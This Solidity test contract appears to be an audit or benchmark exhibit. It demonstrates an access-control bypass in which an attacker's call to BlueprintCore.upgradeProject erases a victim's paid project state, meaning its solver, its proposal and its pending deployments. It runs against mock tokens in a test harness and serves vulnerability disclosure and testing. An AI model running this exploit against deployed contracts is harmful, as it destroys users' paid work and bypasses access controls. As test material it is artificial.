// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_579_L05_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xB0B);
    address internal constant ATTACKER = address(0xBAD);
    uint256 internal constant COST = 100e18;
    string internal constant PROPOSAL = "base64Proposal";
    string internal constant SERVER = "https://server.example";

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        _configurePayment();
        _createVictimProject();

        (, , bytes32[] memory beforeIds) = blueprint.getProjectInfo(projectId);
        assertEq(beforeIds.length, 1, "pending deployment missing before attack");

        bytes memory data = abi.encodeWithSelector(
            BlueprintCore.upgradeProject.selector,
            projectId
        );

        vm.prank(ATTACKER);
        bool ok = _bypass("attackerResetsProject", address(blueprint), data);
        assertTrue(ok, "access-control bypass failed");

        (address solver, bytes32 proposalId, bytes32[] memory afterIds) =
            blueprint.getProjectInfo(projectId);
        assertEq(solver, address(0), "solver not reset");
        assertEq(proposalId, bytes32(0), "proposal request not reset");
        assertEq(afterIds.length, 0, "pending deployment request not erased");
    }

    function _configurePayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _createVictimProject() private {
        mockToken.mint(VICTIM, COST);

        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), COST);

        vm.prank(VICTIM);
        blueprint.createAgentWithToken(
            projectId,
            PROPOSAL,
            address(0),
            SERVER,
            address(mockToken)
        );
    }
}
